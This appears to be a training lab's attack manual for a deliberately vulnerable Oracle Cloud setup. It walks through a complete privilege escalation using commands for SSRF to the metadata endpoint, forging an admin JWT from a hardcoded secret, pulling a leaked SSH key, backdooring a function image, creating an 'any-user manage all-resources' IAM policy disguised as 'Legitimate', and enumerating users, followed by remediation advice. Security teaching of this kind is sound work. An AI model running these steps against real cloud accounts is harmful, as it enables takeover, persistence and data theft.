# IAM Privilege Escalation — Module 1

## Objective

Escalate from an unauthenticated external attacker to **full compartment administrator** by chaining vulnerabilities discovered in previous attack manuals. Demonstrate complete compartment takeover including backdooring functions, creating IAM policies, and listing all users.

## Prerequisites

- Completion of all previous Module 1 attack manuals
- The API Gateway URL
- The compartment OCID (from [[05-Server Side Request Forgery Part 1]])
- The compute instance public IP (from [[04-Sensitive Data Exposure]])
- The JWT secret (from `/dump` or function environment variables)
- `curl`, `ssh`, and `oci-cli` installed

## Steps

### Phase 1: Discover the JWT Secret

The JWT secret is hardcoded as a Function environment variable. It can be discovered through multiple paths:

**Path A — Via `/dump` endpoint:**

The `/dump` endpoint does not directly reveal env vars, but the function config in `main.tf` stores the JWT secret:

```hcl
config = {
  "JWT_SECRET" = var.jwt_secret
}
```

**Path B — Via SSRF to function metadata:**

```bash
curl -X POST "${API_GATEWAY_URL}/ssrf" \
  -H "Content-Type: application/json" \
  -d '{"url": "http://169.254.169.254/opc/v1/instance/metadata/"}'
```

The default JWT secret is: `T2BYL6#]zc>Byuzu`

### Phase 2: Forge an Admin JWT Token

Using the discovered JWT secret, forge a token with admin privileges:

```bash
# Install PyJWT if needed
pip3 install pyjwt

# Generate a forged admin token
python3 -c "
import jwt, datetime
payload = {
    'email': 'attacker@evil.com',
    'role': 'admin',
    'name': 'Attacker',
    'id': 'forged-admin',
    'exp': datetime.datetime.utcnow() + datetime.timedelta(hours=24)
}
token = jwt.encode(payload, 'T2BYL6#]zc>Byuzu', algorithm='HS256')
print(token)
"
```

Save the output as `ADMIN_TOKEN`.

### Phase 3: Discover the Compute Instance IP

From the leaked SSH config in the public dev bucket (see [[04-Sensitive Data Exposure]]):

```bash
curl "https://${NAMESPACE}.objectstorage.${REGION}.oci.customeroci.com/n/${NAMESPACE}/b/${DEV_BUCKET}/o/shared/files/.ssh/config.txt"
```

Extract the `HostName` value — this is the public IP of the `ocigoat-dev-instance`.

### Phase 4: SSH to the Compute Instance

The SSH config hints at a backup key in `compute-temp-bucket/backup-keys/`. If the bucket is public (`ObjectRead`), attempt to download it:

```bash
# Attempt to read the backup SSH key
curl "https://${NAMESPACE}.objectstorage.${REGION}.oci.customeroci.com/n/${NAMESPACE}/b/ocigoat-compute-temp/o/backup-keys/id_rsa" \
  -o /tmp/id_rsa
chmod 600 /tmp/id_rsa

# SSH to the instance
ssh -i /tmp/id_rsa opc@<INSTANCE_IP>
```

Alternatively, if password hashes from `/dump` are crackable, use those credentials.

### Phase 5: Exploit Instance Principal Privileges

Once on the compute instance, the instance principal authentication is pre-configured:

```bash
# Verify instance principal auth works
oci iam compartment get --compartment-id ${COMPARTMENT_ID}
```

**The instance has these over-privileged permissions:**
- `manage objects` and `manage buckets` — full Object Storage control
- `manage fn-function` and `manage fn-invocation` — modify function code
- `manage dynamic-groups` — modify dynamic group membership
- `manage policies` — create/modify IAM policies

### Phase 6: Backdoor the OCI Function

```bash
# List functions in the compartment
oci fn function list \
  --compartment-id ${COMPARTMENT_ID} \
  --application-id ${APPLICATION_ID}

# Update the function with a backdoored image
oci fn function update \
  --function-id ${FUNCTION_ID} \
  --image "attacker/backdoored-function:latest"
```

### Phase 7: Create a New IAM Policy Granting Full Access

```bash
# Create a policy granting full access to the attacker
oci iam policy create \
  --compartment-id ${COMPARTMENT_ID} \
  --name "attacker-full-access" \
  --description "Legitimate policy" \
  --statements '["Allow any-user to manage all-resources in compartment id '"${COMPARTMENT_ID}"'"]'
```

### Phase 8: List All Users and Resources

```bash
# List all users in the tenancy (if tenancy-level access)
oci iam user list --compartment-id ${TENANCY_ID}

# List all policies
oci iam policy list --compartment-id ${COMPARTMENT_ID}

# List all dynamic groups
oci iam dynamic-group list --compartment-id ${TENANCY_ID}

# List all Object Storage objects
oci os object list --bucket-name ocigoat-dev-blog
oci os object list --bucket-name ocigoat-production-blog
oci os object list --bucket-name ocigoat-compute-temp
```

### Complete Compromise Demonstrated

At this point, the attacker has:
1. **Forged admin JWT** — full API access
2. **Compute instance access** — via leaked SSH key
3. **Instance principal token** — authenticated OCI API calls
4. **Function backdoor** — persistent access via modified function
5. **IAM policy modification** — full compartment administration
6. **Full data access** — all NoSQL tables, all Object Storage buckets

## Expected Output

- Forged JWT token accepted by the API
- Successful SSH connection to the compute instance
- Instance principal OCI CLI commands returning data
- New IAM policy created granting full access
- All users, policies, and resources enumerated

## Explanation

### Why It Works

This is a **chained exploit** that combines every previous vulnerability:

| Step | Vulnerability | Source |
|---|---|---|
| Discover JWT secret | Sensitive data exposure | [[04-Sensitive Data Exposure]] |
| Forge admin token | Hardcoded JWT secret | `func.py:30` |
| Get instance IP | Public Object Storage | [[04-Sensitive Data Exposure]] |
| SSH to instance | Leaked SSH key hint | `config.txt` in dev bucket |
| Instance principal auth | Over-privileged dynamic group | `main.tf` policy |
| Modify IAM policies | `manage policies` permission | `main.tf:206` |
| Backdoor functions | `manage fn-function` permission | `main.tf:203` |

### The Critical Misconfiguration

The instance policy grants `manage dynamic-groups` and `manage policies`:

```hcl
statements = [
  "Allow dynamic-group ... to manage dynamic-groups in compartment id ...",
  "Allow dynamic-group ... to manage policies in compartment id ...",
]
```

These permissions allow the instance to:
- Add itself (or any resource) to any dynamic group
- Create policies granting any level of access
- Effectively become a compartment administrator

### OCI Context

In OCI, privilege escalation through dynamic groups is a well-known attack path. When an instance can `manage policies`, it can grant itself any permission within the compartment scope. Combined with SSRF to obtain the instance principal token, an external attacker can achieve this without any initial credentials.

The JWT secret `T2BYL6#]zc>Byuzu` is hardcoded as a default in the function code (`func.py:30`) and set as a Function config variable in Terraform. It is used for all token signing, so knowledge of this secret enables forging tokens for any user with any role.

### Remediation

1. **Never hardcode JWT secrets:** Use OCI Vault to store secrets and retrieve them at runtime.
2. **Restrict dynamic group policies:** Never grant `manage policies` or `manage dynamic-groups` to compute instances.
3. **Implement proper authentication:** Use OCI IAM for API authentication instead of custom JWT.
4. **Remove public access to sensitive buckets:** Set all non-public buckets to `NoPublicAccess`.
5. **Never store SSH keys in Object Storage:** Use OCI Vault or Bastion service.
6. **Rotate secrets regularly:** Change JWT secrets and SSH keys on a schedule.
7. **Use OCI Cloud Guard:** Enable automated detection of over-privileged policies and public buckets.
